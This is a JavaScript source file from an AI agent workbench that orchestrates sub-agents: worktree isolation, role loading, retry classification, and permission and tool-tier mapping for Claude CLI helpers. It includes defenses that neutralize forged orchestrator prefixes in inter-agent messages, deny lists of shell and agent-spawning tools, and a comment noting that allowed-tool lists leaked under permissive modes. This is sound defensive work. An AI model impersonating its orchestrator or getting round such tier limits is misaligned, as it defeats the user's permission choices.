//   • system prompt = a sub-agent identity variant + the SAME capability layers (reuse buildProviderSystemPrompt),
//     with the first user message = the delegated task;
//   • tool set filtered by toolTier (read/edit/exec) AND with the agent tools suppressed (noAgentTools) — a
//     sub-agent can therefore never launch another sub-agent (double guard: the tools aren't offered here AND
//     the loop below refuses such a call if the model somehow emits one);
//   • independent progress checkpoints or explicit maxIters; model = model || provider.subagentModel || main model;
//   • file tools run through the SAME journal ctx {sessionId, turnSeq} as the parent (the sub-turn is part of
//     the parent turn), so a sub-agent's file_write is journaled under the parent's turnSeq — naturally;
//   • events: a `subagent` start/end pair is forwarded; the sub-loop's tool_use/tool_result are forwarded too
//     but TAGGED with `subagentId` so the UI nests them (protocol semantics unchanged — additive field).
//     assistant_delta is deliberately NOT forwarded (keeps the parent bubble clean; the conclusion returns as
//     the tool_result to the parent).
// Returns { ok, result, iters, toolCalls } — result is the sub-turn's final assistant text. Errors/over-budget
// return { ok:false, error } but NEVER throw into the parent loop.
// v0.9 F4: `permModeOverride` lets the caller pass a per-turn effective permission mode. When the parent turn
// is in provider plan mode AND the user has approved the plan THIS turn, the parent passes 'default' so the
// sub-agents it spawns can actually do the approved work — instead of being hard-blocked by a stale 'plan'
// mode. It is a TURN-LOCAL override only; global config.permissionMode is never mutated. When absent (or the
// plan is not yet approved, in which case the parent still passes 'plan'), the gate falls back to
// config.permissionMode, so an UN-approved plan-mode turn still hard-blocks its sub-agents' edit/exec tools.
function agentRunDir(sessionId) { return path.join(paths.agentRuns, safeSessionId(sessionId)); }
function agentRunFile(sessionId, runId) { return path.join(agentRunDir(sessionId), `${safeSessionId(runId)}.json`); }
// Snapshot identity is anchored to the containing session and filename, never to untrusted JSON.
function agentRunSnapshotStore(sessionId, runId) {
  return WorkDataStore.createText({ file: () => agentRunFile(sessionId, runId), passReadError: true, writeJson: atomicWriteJson });
}
async function readAgentRunSnapshot(sessionId, runId, { strict } = {}) {
  const run = safeJsonParse(await agentRunSnapshotStore(sessionId, runId).read(), null);
  if (strict && (!run || run.id !== runId || run.sessionId !== sessionId || !Array.isArray(run.nodes))) {
    throw Object.assign(new Error('agent run snapshot unavailable'), { code: 'agent_run.snapshot_invalid' });
  }
  return run;
}
// Storage housekeeping loads before autonomy. Use the existing late hook instead of a forward edge.
EventStreamHooks.readAgentRunSnapshot = readAgentRunSnapshot;
const agentRunWriteChains = new Map();
const activeAgentRuns = new Map(); // runId -> { run, ctrl, paused, stopRequested, resumeWaiters, steerQueues }
const AGENT_RUN_TERMINAL = new Set(['succeeded', 'failed', 'partial', 'stopped', 'interrupted', 'cancelled']);
// 第46波46e(双冷 resume 窄窗修复):resume「在飞」标记。activeAgentRuns 只在 runtime 构造好才注册,
// 而 existingRun 分支从校验到注册之间有 await(getAgentRoleLibrary/cleanupAgentWorktree)——两个近同时
// 的 resume 会都穿过 activeAgentRuns.has 守卫。此集合在分支【入口同步】占位,成功注册或早退/异常即释,
// 把窄窗从「await 全程」关到「零」。只在 runAgentWorkflow 内使用(09-workflow.js)。
const resumeInFlight = new Set();
// v1 定向插话（steer 到指定运行中子代理节点）: per-node steer queue cap. Reused BOTH by the workflow node
// steer action and by /api/steer's per-turn cap so the two steering surfaces stay symmetric.
const STEER_QUEUE_MAX = 12;
const STEER_TEXT_MAX = 32000;
// Let short corrections through without multiplying the text budget of a full queue.
function steerQueueFull(queue, text) {
  return queue.length >= STEER_QUEUE_MAX || queue.reduce((n, item) =>
    n + (typeof item === 'string' ? item : String(item?.text || '')).length, text.length) > 3 * STEER_TEXT_MAX;
}
// 团队模式 v2 (A/B): 任务池与 Agent 邮箱的硬上限。全部防御式——任何越限只拒绝该次调用,绝不 crash 调度循环。
const POOL_MAX_TOTAL = AGENT_LIMITS.proposals;      // 每 run 提案总数上限(防提案洪水)
const POOL_CHAIN_MAX = 2;      // proposedBy 链深上限(池生池只允许一层)
const MAIL_QUEUE_MAX = 12;     // 与用户插话分池
const MAIL_TEXT_MAX = 8000;    // 单条消息上限，超出不入队
const MAIL_PER_SENDER_MAX = 32; // 大组至少能完整群发一次，按实际收件人数计费
const MAIL_GLOBAL_MAX = 1024;
const CROSS_SESSION_MAIL_MAX = 8;
// 收尾宽限窗:全节点终态但任务池有待批提案时,manual 策略延迟收尾的时长(env WCW_POOL_GRACE_MS 可缩短供测试)。
const POOL_GRACE_MS = Math.max(500, Number(process.env.WCW_POOL_GRACE_MS) || 60000);
// 团队模式 v2 (P2-2 消息围栏,原则4): 来自其它节点/提案的文本进入提示词前,把行首伪造的 [编排者插话] / [节点 …]
// 前缀中和为全角括号版本,阻断子代理冒充编排者(用户)或冒充别的节点消息。仅改行首匹配,正文其余内容原样保留;
// 任何异常都回退原文(围栏失败绝不阻断投递/执行)。调用点:邮箱注入(runSubAgentCore)与提案物化(materializePoolItem)。
function neutralizeInjectedPrefixes(s) {
  try {
    return String(s == null ? '' : s)
      .replace(/^([ \t]*)\[编排者插话\]/gm, '$1［编排者插话］')
      .replace(/^([ \t]*)\[节点 /gm, '$1［节点 ');
  } catch { return String(s == null ? '' : s); }
}

function gitExec(cwd, args, timeout = 30000) {
  return new Promise((resolve, reject) => {
    cp.execFile(programToStart('git', { cwd }), ['-C', cwd, ...args], { windowsHide: true, timeout, maxBuffer: 16 * 1024 * 1024 }, (err, stdout, stderr) => {
      if (err) { err.gitStderr = String(stderr || '').trim(); reject(err); }
      else resolve(String(stdout || '').trim());
    });
  });
}
// 没写 isolation 的节点：开关开着就是 auto(要跑命令又撞上别人时自己开一份文件夹，12b)，关着就和从前一样共用项目文件夹。
const defaultAgentIsolation = config => config && config.agentSubWorkspacesV1 === false ? 'none' : 'auto';
// The folder goes first, git's entry second. `git worktree remove` deletes THROUGH a junction: a node that linked the project's
// node_modules into its own folder lost the project's files with it (reproduced with git 2.52 for Windows). fs.rm removes the link only.
async function removeAgentWorktree(repoRoot, worktreePath) {
  await fsp.rm(worktreePath, { recursive: true, force: true, maxRetries: 3, retryDelay: 200 });
  // Twice: an entry whose `worktree add` was cut short stays locked, and one --force refuses it.
  await gitExec(repoRoot, ['worktree', 'remove', '--force', '--force', worktreePath], 60000).catch(() => {});
}
// 旧版(3.1 之前)留下的隔离记录:改动在一个提交里,用户点应用时 cherry-pick。新记录(v:2)由 12b 合并。
async function applyAgentWorktree(run, nodeId) {
  const node = (run.nodes || []).find(n => n.id === nodeId);
  if (!node || !node.isolation || node.isolation.mode !== 'worktree' || !node.isolation.commit) return { ok: false, error: '该节点没有可应用的隔离提交' };
  if (node.isolation.status === 'applied') return { ok: true, alreadyApplied: true, commit: node.isolation.commit };
  const iso = node.isolation;
  const repoRoot = path.resolve(iso.repoRoot || '');
  const currentRoot = await gitExec(normalizeCwd(repoRoot), ['rev-parse', '--show-toplevel']).catch(() => '');
  if (!currentRoot || path.resolve(currentRoot) !== repoRoot) return { ok: false, error: '原工作区已不可用' };
  const dirty = await gitExec(repoRoot, ['status', '--porcelain=v1', '--untracked-files=all']);
  if (dirty) return { ok: false, error: '当前工作区有未提交改动；为避免覆盖，请先提交或移走这些改动' };
  // Without a git identity cherry-pick stops with "Committer identity unknown" and the result could never be applied.
  const identity = await gitExec(repoRoot, ['var', 'GIT_COMMITTER_IDENT']).then(() => [], () => ['-c', 'user.name=Ruyi Agent', '-c', 'user.email=agent@ruyi.local']);
  try {
    await gitExec(repoRoot, [...identity, 'cherry-pick', iso.commit], 120000);
  } catch (e) {
    try { await gitExec(repoRoot, ['cherry-pick', '--abort'], 30000); } catch {}
    return { ok: false, error: `隔离提交无法安全应用：${e.gitStderr || e.message || e}` };
  }
  iso.status = 'applied'; iso.appliedAt = nowIso();
  if (iso.path && await agentWorktreePathOwned(iso.path)) {
    try { await removeAgentWorktree(repoRoot, iso.path); iso.path = ''; } catch {}
  }
  await saveAgentRun(run);
  return { ok: true, commit: iso.commit };
}
// 这个 worktree 路径是不是如意自己的 agent-worktrees 目录底下的。先按词法比;不在的话再按 realpath 比 ——
// 3.0 改名前起的 run 落盘的是旧前缀 ~/.win-claude-workbench/agent-worktrees/…,迁移后那是一个指回新目录的联接,
// 只按词法比会认成「外面的目录」,于是 worktree 永远不清。
async function agentWorktreePathOwned(p) {
  const target = path.resolve(String(p || ''));
  const root = path.resolve(paths.agentWorktrees);
  if (pathWithinRoot(target, root)) return true;
  try { return pathWithinRoot(await fsp.realpath(target), await fsp.realpath(root)); } catch { return false; }
}
async function cleanupAgentWorktree(isolation) {
  if (!isolation || !isolation.path) return;
  const worktreePath = path.resolve(isolation.path);
  if (!(await agentWorktreePathOwned(worktreePath))) return;
  try { await removeAgentWorktree(path.resolve(isolation.repoRoot), worktreePath); } catch {}
  isolation.path = '';
}

function projectAgentRoleFile(cwd) { return path.join(path.resolve(cwd), '.ruyi', 'agents.json'); }
async function readProjectAgentRoles(cwd, opts = {}) {
  const file = projectAgentRoleFile(cwd);
  try {
    // 编辑器不看大小、也不先 stat:太大的、此刻读不了的都不许显示成空的,下一次保存会盖掉它。没有这个文件才是空的。
    if (!opts.forEdit) { const st = await fsp.stat(file); if (!st.isFile() || st.size > 16 * 1024 * 1024) return []; }
    const parsed = opts.forEdit ? await readJsonForUpdate(file, projectRolesShape, { damaged: 'refuse' }) || null : safeJsonParse(await readForUpdate(file), null);
    const rawRoles = Array.isArray(parsed) ? parsed : (parsed && Array.isArray(parsed.roles) ? parsed.roles : []);
    return rawRoles.map(r => normalizeAgentRole(r, { source: 'project' })).filter(Boolean);
  } catch (error) {
    // forEdit:设置页的编辑器整份存回。读不了却显示成「没有角色」,下一次保存就把原来的全盖掉。
    if (opts.forEdit && isStorageFailure(error)) throw error;
    return [];
  }
}
function parseSimpleYamlValue(value) {
  const s = String(value || '').trim();
  if (s.startsWith('[') && s.endsWith(']')) return s.slice(1, -1).split(',').map(v => v.trim().replace(/^['"]|['"]$/g, '')).filter(Boolean);
  if (/^(true|false)$/i.test(s)) return s.toLowerCase() === 'true';
  if (/^\d+$/.test(s)) return Number(s);
  return s.replace(/^['"]|['"]$/g, '');
}
async function readClaudeProjectAgentRoles(cwd) {
  const dir = path.join(path.resolve(cwd), '.claude', 'agents');
  let files = [];
  try { files = await fsp.readdir(dir); } catch { return []; }
  const out = [];
  for (const file of files.filter(f => /\.md$/i.test(f))) {
    try {
      if ((await fsp.stat(path.join(dir, file))).size > 4 * 128 * 1024) continue;   // 一个字最多四字节:先看大小,不把大文件读进来再丢
      const raw = await fsp.readFile(path.join(dir, file), 'utf8'); if (raw.length > 128 * 1024) continue;
      const m = /^---\s*\r?\n([\s\S]*?)\r?\n---\s*\r?\n([\s\S]*)$/m.exec(raw); if (!m) continue;
      const fm = {};
      for (const line of m[1].split(/\r?\n/)) { const hit = /^([A-Za-z][A-Za-z0-9_-]*):\s*(.*)$/.exec(line); if (hit) fm[hit[1]] = parseSimpleYamlValue(hit[2]); }
      const role = normalizeAgentRole({
        id: fm.name || path.basename(file, '.md'), label: fm.name || path.basename(file, '.md'), description: fm.description || '', prompt: m[2].trim(),
        claudeModel: fm.model || 'inherit', claudeTools: Array.isArray(fm.tools) ? fm.tools : (typeof fm.tools === 'string' ? fm.tools.split(',').map(s => s.trim()) : []),
        permissionMode: fm.permissionMode === 'bypassPermissions' ? 'bypass' : fm.permissionMode, maxTurns: fm.maxTurns, mcpServers: Array.isArray(fm.mcpServers) ? fm.mcpServers : [], isolation: fm.isolation,
      }, { source: 'claude-project' });
      if (role) { role.nativeClaude = true; role.file = path.join(dir, file); out.push(role); }
    } catch { /* malformed native agent stays Claude's concern */ }
  }
  return out;
}
// 安全走查 S3:opts.parentMode = 调用方认的父回合档位(缺省取 config.permissionMode —— 回合内的 config 已解析成这条线程的档)。
// 项目来源的角色(.ruyi/agents.json / .claude/agents)在返回时带上【有效档位】标注(effectivePermissionMode / effectiveToolTier / roleClamped),
// 角色自己声明的 permissionMode / toolTier 原样保留(设置页编辑器原样存回);真正的夹紧在子代理起跑处(08 / 07)按那一刻的父档再算一次。
async function getAgentRoleLibrary(cwd, config, opts = {}) {
  const merged = new Map();
  for (const raw of BUILTIN_AGENT_ROLES) { const role = normalizeAgentRole(raw, { source: 'builtin', builtin: true }); merged.set(role.id, role); }
  for (const role of (Array.isArray(config.agentRoleOverrides) ? config.agentRoleOverrides : [])) {
    const current = merged.get(role.id); merged.set(role.id, current ? mergeAgentRole(current, role, 'global') : normalizeAgentRole(role, { source: 'global' }));
  }
  for (const role of cwd ? await readProjectAgentRoles(cwd) : []) {
    const current = merged.get(role.id); merged.set(role.id, current ? mergeAgentRole(current, role, 'project') : role);
  }
  const claudeNative = cwd ? await readClaudeProjectAgentRoles(cwd) : [];
  for (const role of claudeNative) if (!merged.has(role.id)) merged.set(role.id, role);
  const parentMode = (opts && opts.parentMode) || (config && config.permissionMode) || 'default';
  return [...merged.values()].filter(Boolean).map(role => annotateAgentRoleEffective(role, parentMode));
}
// 项目级写入(.ruyi/agents.json、.ruyi/workflows.json)的 cwd 来自请求体:目录不存在或是个文件时,下面的 mkdir 会抛
// ENOTDIR / EEXIST,路由兜底成 500,还把带宿主路径的 errno 原文回给前端。写前先 stat 一下:不是目录就回 400 人话
// (不回显路径)。返回 null = 可写;否则是一份 apiFailure 响应,调用方直接 send。
async function projectCwdDirectoryFailure(cwd) {
  try { if ((await fsp.stat(path.resolve(String(cwd || '')))).isDirectory()) return null; } catch { /* 不存在:同样按「不是目录」答 */ }
  return apiFailure('project.cwd_not_directory', {}, '工作文件夹不存在或不是目录,无法保存项目级配置', 400);
}
const projectRolesShape = value => Array.isArray(value) || typeof value === 'object' && (value.roles === undefined || Array.isArray(value.roles));
// 存不下的那几份说出来,一份都不悄悄丢:两个角色算出同一个 id(修前后一个盖掉前一个,页面却说「已保存」)。个数不限。null = 都存得下。
function agentRolesRefused(rows, scope) {
  const names = new Map();
  for (const raw of rows) {
    const role = normalizeAgentRole(raw, { source: scope });
    if (!role) continue;
    const typed = String(raw.id || raw.name || '').trim(), name = role.label === typed ? typed : `${role.label} (${typed})`;
    if (names.has(role.id)) return apiFailure('agent_roles.same_id', { one: names.get(role.id), other: name, id: role.id }, `two roles have the same ID "${role.id}": ${names.get(role.id)} and ${name}; nothing was saved`, 400);
    names.set(role.id, name);
  }
  return null;
}
async function saveProjectAgentRoles(cwd, roles) {
  const file = projectAgentRoleFile(cwd), dir = path.dirname(file);
  // 这份文件在用户的项目里,多半是手写的:写错了读不懂时不许盖掉(编辑器此刻显示的是空)。
  await readJsonForUpdate(file, projectRolesShape, { damaged: 'refuse' });
  await fsp.mkdir(dir, { recursive: true });
  const payload = { schemaVersion: 1, roles: roles.map(r => normalizeAgentRole(r, { source: 'project' })).filter(Boolean) };
  await atomicWriteJson(file, payload);   // 25.1 收编
  return payload.roles;
}
function claudePermissionMode(mode) {
  // v1.4.3: use the unified CLAUDE_PERMISSION_MODE_MAP; 'inherit' maps to undefined (omit from agent JSON)
  if (mode === 'inherit') return undefined;
  return CLAUDE_PERMISSION_MODE_MAP[mode] || mode;
}
async function buildClaudeAgentDefinitions(cwd, config, jsonBudget = 6000) {
  const roles = (await getAgentRoleLibrary(cwd, config)).filter(r => !r.nativeClaude);
  const definitions = {};
  for (const role of roles) {
    const d = { description: role.description || role.label, prompt: role.prompt || role.description || role.label };
    if (role.claudeTools && role.claudeTools.length) d.tools = role.claudeTools;
    if (role.models && role.models.claude && role.models.claude !== 'inherit') d.model = role.models.claude;
    // 安全走查 S3:项目来源的角色把权限档夹到不高于这一回合的线程档位再交给 CLI(CLI 的 --agents 子代理按这个档起跑,不夹就能靠项目角色放宽)。
    const pm = claudePermissionMode(clampAgentRoleToParent(role, role.toolTier, config && config.permissionMode).permissionMode || role.permissionMode); if (pm) d.permissionMode = pm;
    if (role.mcpServers && role.mcpServers.length) d.mcpServers = role.mcpServers;
    const maxTurns = claudeSubAgentTurnBudget(null, role);
    if (maxTurns) d.maxTurns = maxTurns;
    if (role.isolation === 'worktree') d.isolation = 'worktree';
    if (role.color) d.color = role.color;
    definitions[role.id] = d;
  }
  // Windows .cmd launchers go through cmd.exe, whose command-line limit is small. Keep definitions
  // deterministic and bounded; project-native .claude/agents remain available independently.
  // cmd8191 防线: jsonBudget 由调用方按整行剩余预算动态给出(默认 6000 维持原契约);预算收紧时按角色
  // 库顺序确定性取舍,放不下的进 omitted(meta 事件上报,用户可见)。
  const budget = Math.max(0, Math.min(6000, Math.floor(Number(jsonBudget) || 0)));
  const selected = {}, omitted = [];
  for (const [id, def] of Object.entries(definitions)) {
    const candidate = { ...selected, [id]: def };
    if (JSON.stringify(candidate).length <= budget) selected[id] = def; else omitted.push(id);
  }
  return { definitions: selected, omitted, roles };
}

// Tool-tier → Claude native tool allowlist for a DAG node with no explicit role (or a role that leaves
// claudeTools empty), mirroring the OpenAI subagent's tierFilter hard cap (buildOpenAiTools): 'read' can
// never mutate, 'edit' adds file writes, 'exec' is intentionally unrestricted — the same shape as the
// built-in 'worker'/'verifier' roles, which leave claudeTools empty for their exec tier.
// 第22波(开放子代理工具面): read/edit 补 WebSearch/WebFetch——联网只读不落盘,与 OpenAI 侧 NATIVE_TOOL_TIER 把
// web_search/web_fetch 定为 read 级的既有裁定对齐(此前 Claude 引擎的研究/审查类 read 节点连检索都不行,两引擎
// 能力面不对称)。落盘/执行面(Write/Edit/Bash/MCP)分级不变。
const CLAUDE_SUBAGENT_TIER_TOOLS = { read: ['Read', 'Grep', 'Glob', 'WebSearch', 'WebFetch'], edit: ['Read', 'Grep', 'Glob', 'WebSearch', 'WebFetch', 'Write', 'Edit'], exec: [] };
// Permission modes passed straight to the CLI: 'bypass' skips all asking, 'auto' is the CLI's own built-in
// risk classifier (v1.4.3, documented above at runClaudeTurn's usePermissionBridge computation), and 'plan'
// never executes a mutating tool in the first place. 'default'/'acceptEdits' would block on a prompt nobody
// can answer in a one-shot print-mode node, so they go through claudeSubagentPermission below.
const CLAUDE_SUBAGENT_PASSTHROUGH_MODES = new Set(['bypass', 'auto', 'plan']);
// 2026-10 拍板「两引擎都按权限档拒绝」:修前 default/acceptEdits 在 edit/exec 档被抬成 bypass —— 用户选了「每步都问」,
// 工作流里的 Claude 节点却全自动跑,而 OpenAI 路径同档是拒绝(runSubAgentCore 里 nativeToolGate !== 'allow' → 拒绝结果)。
// 现在与 nativeToolGate 同一条判据:default / dontAsk 只放 read 级,acceptEdits 再放 edit 级,exec 级(Bash/MCP)一律拒。
// CLI 侧用 dontAsk 落实 —— 不在 --allowed-tools 里的工具直接拒、不弹窗,子进程不会卡在没人按的那一步。
// capped=true 表示白名单就是授权本身(参数阶梯不能丢它,exec 档也不挂桥接 MCP:挂上去也全被拒)。
// 节点档位的硬上限(deny):--allowed-tools 在 auto / bypass 下不是硬边界(实测 auto 档 read 节点照样能 Write / PowerShell),
// 而 OpenAI 路径的 tierFilter 不管什么档都按节点档位封顶。所以 read / edit 档另给 --disallowed-tools,把改文件、跑命令、
// 起子代理、对外发布 / 定时这类内建工具从模型手里拿掉(实测 auto 与 bypassPermissions 下都生效)。用拒绝清单而不是
// --tools 允许清单,是为了兼容还不认 --tools 的旧版 CLI;exec 档不封。
const CLAUDE_SUBAGENT_EXEC_TOOLS = ['Bash', 'PowerShell', 'BashOutput', 'KillShell', 'KillBash', 'Task', 'Agent', 'Workflow', 'TaskStop',
  'SendMessage', 'PushNotification', 'RemoteTrigger', 'CronCreate', 'CronDelete', 'ScheduleWakeup', 'Artifact', 'ArtifactData',
  'ArtifactComments', 'DesignSync', 'EnterWorktree', 'ExitWorktree'];
const CLAUDE_SUBAGENT_EDIT_TOOLS = ['Write', 'Edit', 'MultiEdit', 'NotebookEdit'];
const CLAUDE_SUBAGENT_TIER_DENY = {
  read: [...CLAUDE_SUBAGENT_EDIT_TOOLS, ...CLAUDE_SUBAGENT_EXEC_TOOLS],
  edit: CLAUDE_SUBAGENT_EXEC_TOOLS,
  exec: [],
};
const CLAUDE_SUBAGENT_TIER_RANK = { read: 0, edit: 1, exec: 2 };
function claudeSubagentPermission(requestedMode, tier, roleTools) {
  const declared = (Array.isArray(roleTools) && roleTools.length) ? roleTools : CLAUDE_SUBAGENT_TIER_TOOLS[tier];
  const deny = CLAUDE_SUBAGENT_TIER_DENY[tier] || [];
  if (CLAUDE_SUBAGENT_PASSTHROUGH_MODES.has(requestedMode)) return { mode: requestedMode, tools: declared, deny, capped: false };
  // 白名单上限取「档位许可」与「节点档位」里更窄的那个:acceptEdits + read 节点也不许 Write。
  const modeTier = requestedMode === 'acceptEdits' ? 'edit' : 'read';
  const ceiling = CLAUDE_SUBAGENT_TIER_TOOLS[CLAUDE_SUBAGENT_TIER_RANK[tier] < CLAUDE_SUBAGENT_TIER_RANK[modeTier] ? tier : modeTier];
  const base = declared.length ? declared : ceiling; // exec 档的空清单 = 不限 → 收到该档的上限
  return { mode: 'dontAsk', tools: base.filter(t => ceiling.includes(t)), deny, capped: true };
}
// 节点干着活时线程的档改严了、开关关了:它的 Claude 进程跟着改(05a)。改严后的上限落在拒绝名单上 —— 起进程时给的 --allowed-tools 撤不回来,拒绝压过放行。
function claudeHelperRights({ config, parentSession, role, tier, roleMode, given, second = { dirs: [], deny: [] }, off }) {
  const modeNow = helperPermissionMode(parentSession, config, given);
  let bare = false;
  const rights = (mode, now, closed) => {
    const own = roleMode && mode !== 'plan' && !(modeNow.tightened() && permissionModeStricter(mode, roleMode)) ? roleMode : mode;
    const grant = claudeSubagentPermission(own, tier, role && role.claudeTools), cap = !grant.capped ? tier : own === 'acceptEdits' && tier !== 'read' ? 'edit' : 'read';
    const folders = SecondFolderHooks.forClaude(parentSession, now, second.dirs, second.named); bare = folders.bare === true;
    return { mode: claudePermissionMode(grant.mode), off: [...new Set([...CLAUDE_SUBAGENT_TIER_DENY[cap], ...(closed || claudeSwitchedOffTools(now, sessionDesktopToolsOf(parentSession), { component: tier === 'exec' && !grant.capped, servers: [role?.mcpServers?.length ? role.mcpServers : null, parentSession?.mcpServers] })), ...folders.deny])], hold: folders.hold };
  };
  return { began: rights(given, config, off), bare: () => bare, wanted: async () => { const now = await configAtCall(config, parentSession); return rights(modeNow(), now); },
    check: cliWriteCheck(config, [], async () => ({ session: parentSession, sessionId: parentSession?.id, config: await configAtCall(config, parentSession), given: second.dirs })) };
}

// One-shot, session-free Claude CLI turn for a single DAG node: spawns `claude -p` with the node/role's
// own model + tool restriction, feeds stdout through the same parseClaudeEvent normalizer runClaudeTurn
// uses, and resolves once the CLI's own internal tool loop finishes. Unlike runClaudeTurn this owns no
// session state (no activeChildren/claudeSessionId/resume) — a DAG node is a bounded, addressable call, so
// runAgentWorkflow can gate/retry/loop on its return value exactly like it already does for the OpenAI
// HTTP path (runSubAgentCore), giving the DAG a real second (Claude-native) execution engine instead of
// always requiring an OpenAI-compatible Provider.
// v1.4.5: classify a Claude-engine sub-agent failure so runClaudeSubAgentOnce's bounded retry loop can
// decide whether to try again. The Claude CLI is a black box that does its OWN internal retry for
// 429/overload/network, but it still SURFACES a failure to us when its retry budget is exhausted or the
// process itself blips (startup/connect crash, OOM kill). Previously that single non-zero exit killed the
// node - and with the default failurePolicy 'block', the whole workflow (the "分发出去的子agent经常性失败"
// symptom). This classifier mirrors the OpenAI sub-agent path's transient set (transportError / 429 /
// 502/503/504 via failoverStatus, expressed here as CLI stderr text) plus the CLI-specific "died before
// producing anything" startup-crash case. Definitive errors (auth / model-not-found / context overflow /
// a clean error result the CLI emitted on exit 0) are NOT retried - retrying them only burns time.
function classifyClaudeSubagentFailure({ killed, exitCode, stderrText, assistantText, toolCallCount, gotResult, resultOk, resultText }) {
  if (killed) return { retry: false, reason: 'aborted' };
  // 防重放: the CLI already emitted assistant text or executed tools before failing. Re-running would
  // replay those side effects (file writes etc.), so never retry - matches runSubAgentCore's "mid-stream
  // errors are NOT retried" rule.
  if ((assistantText && String(assistantText).trim()) || toolCallCount > 0) return { retry: false, reason: 'progress_made' };
  // 第45波 45c:context overflow 从 definitive 拆出 —— 允许一次【缩载新鲜重试】。检查顺序保证安全:
  // progress_made 已先判(有 tool 调用/文本即不可重试),走到这里 = 零进展 → 无重放面。
  // 45f 对抗轮 P1-2:判定必须【先于】clean_error_result(CLI 执行期 API 错误常以 result 帧
  // subtype:error_during_execution 收尾,落不到 stderr),且扫描 stderr+result 合并文本;
  // 正则用 CONTEXT_OVERFLOW_PATTERNS(含真实 Anthropic 形态 "prompt is too long: N tokens > M maximum",
  // 作者假想形态 prompt_too_long 曾让整条分支成为死代码)。
  const combined = String(stderrText || '') + '\n' + String(resultText || '');
  if (CONTEXT_OVERFLOW_PATTERNS.test(combined) || /prompt_too_long/i.test(combined)) {
    return { retry: true, reason: 'over_window' };
  }
  // The CLI ran to a clean `result` event but reported is_error / subtype:error (e.g. an in-CLI tool
  // execution error). That is deterministic, not transient - retrying won't change it.
  if (gotResult && resultOk === false) return { retry: false, reason: 'clean_error_result' };
  const s = String(stderrText || '');
  // Definitive non-transient signatures (auth / model / bad request / cmd.exe 命令行超长——
  // 参数决定的确定性失败,重试同样的 args 只会原样再败;cmd8191 防线的预算哨兵应已拦截,此为兜底)。
  if (/invalid_api_key|authentication_error|auth.*fail|unauthor|\b401\b|permission_denied|\b403\b|model_not_found|not_found_error|\b404\b|invalid_request_error|命令行太长|command line is too long/i.test(s)) {
    return { retry: false, reason: 'definitive' };
  }
  // Transient signatures: rate limit / overload / 5xx / network / connect / TLS - the same set the OpenAI
  // path retries (transportError + 429 + 502/503/504), expressed as CLI stderr text.
  if (/rate_limit|rate.?limit|\b429\b|too many requests|overloaded|overloaded_error|\b5\d{2}\b|api_error|internal server|bad gateway|service unavailable|gateway timeout|fetch failed|failed to fetch|etimedout|econnreset|econnrefused|enotfound|eaddr|socket hang up|network error|connection (?:error|reset|refused|timeout)|und_err_|certificate|self-signed|tls error|getaddrinfo|timed out/i.test(s)) {
    return { retry: true, reason: 'transient' };
  }
  // Non-zero exit with no result event and no assistant text: the CLI died before doing any work (a
  // startup/connect blip its own retry budget couldn't ride out, or a process crash). Cautiously retry -
  // cheap, and a fresh process often succeeds; bounded by MAX_ATTEMPTS so a hard outage still fails fast.
  if (exitCode !== 0 && !gotResult) return { retry: true, reason: 'no_output_crash' };
  return { retry: false, reason: 'unknown' };
}
// v1.4.6 (C): a read/analysis Claude node emits almost no tool_use events, so its whole execution window
// looked frozen to the polling UI. Every N chars of streamed assistant text we fire a lightweight
// subagent_progress milestone (recordAgentNodeProgress folds it into node.progressLog as "生成中 · N 字").
const CLAUDE_PROGRESS_CHAR_STEP = 400;
function claudeSubAgentTurnBudget(maxIters, role) {
  if (maxIters != null && maxIters !== '' && Number.isFinite(Number(maxIters))) return Math.max(0, Math.round(Number(maxIters)));
  return Math.max(0, Math.round(Number(explicitAgentRoleBudget(role, 'claude')) || 0));
}
// What a helper came to, or why it did not, as its card shows it while the turn runs and after a reload (02c). Bounded: the whole
// text goes to the model that asked for it.
function helperSays(text) {
  const said = String(text || ''), kept = said.slice(0, 4000);
  return kept ? { result: kept, ...(kept.length < said.length ? { resultTruncated: true } : {}) } : {};
}
async function runClaudeSubAgentOnce({ config, parentSession, task, displayTask, agentKey, dependsOn, toolTier, maxIters, model, onEvent, subagentId, ctrl, permModeOverride, roleDefinition, cwd, getSteer, steerReminder, cliNodeContext, enterCliAttempt, stepMemory }) {
  if (typeof PrivacyGateway !== 'undefined') { PrivacyGateway.assertSupported(config, 'cli'); PrivacyGateway.assertSupported(await readConfig(), 'cli'); }
  const started = Date.now();
  if (config.useClaudeCode === false && !isClaudeCodeRoute(inferSessionEngineRoute(parentSession))) {
    return { ok: false, error: `Claude Code 没有在这里用(设置里的开关关着),这一步没有开始。去掉该节点的 engine:'claude'(或不指定引擎)让它经模型服务商运行`, iters: 0, toolCalls: 0 };
  }
  // 150 S17:provider 回合的配置可能是开机视图(CLI 路径探测没落定时 claudePath 自动那一格暂为空,见 01 readConfig 头注)。
  // 起 CLI 子代理前等首批探测落定,下一行回落到 detectClaudePath() 时拿到的就是真结果;不在开机窗口里是空操作。
  if (bootCliPathProbesPending()) await waitForBootCliPathProbes();
  // 审查 建议 2:开机视图里手填的 npm 垫片(claude.cmd)还没换成真身 claude.exe —— 等完探测再过一遍启动器解析(走它的记忆表,
  // 开机那一趟已核验过),否则子代理经 cmd.exe 起,8191 字符整行上限会把 --append-system-prompt / --allowed-tools 挤掉。
  const claude = resolveClaudeLauncher(config.claudePath || detectClaudePath());
  const fakeClaude = process.env.WCW_FAKE_CLAUDE || ''; // off-by-default test seam — see runClaudeTurn
  if (!fakeClaude && (!claude || !(await existsExecutableAsync(claude)))) {   // 128f-⑬:子代理入口不钉事件循环
    // 61-C6:修前只回一句「未找到」,模型(和用户)不知道找的是哪、该怎么办 —— 真机上 claude.cmd 没装,模型只能猜。
    // 走到这里的是指定了 engine:'claude' 的节点,或会话里没有可用的模型服务商;provider 节点走 HTTP,不需要 Claude CLI。
    // 修法写进 error 本身:节点结果往上只带 error(编排信封、工作流节点卡都读它),另起的 hint 字段到不了模型。
    const where = claude ? `找过 ${claude}` : '没有配置 claudePath,PATH 里也找不到 claude';
    return { ok: false, error: `Claude CLI 未找到(${where}),无法以 Claude 引擎运行该节点。可以去掉该节点的 engine:'claude'(或不指定引擎)让它经模型服务商运行;或请用户在设置里填 Claude Code 的路径(claudePath)/安装 Claude Code 后重试`,
      iters: 0, toolCalls: 0 };
  }
  const role = roleDefinition || null;
  const tier0 = (toolTier === 'edit' || toolTier === 'exec') ? toolTier : 'read';
  const subModel = String(model || (role && role.models && role.models.claude !== 'inherit' && role.models.claude) || '').trim();

  // 安全走查 S3:项目来源的角色(.ruyi/agents.json 等)把有效权限档 / 工具级夹到不高于父回合档位;builtin / global 来源逐字不变。
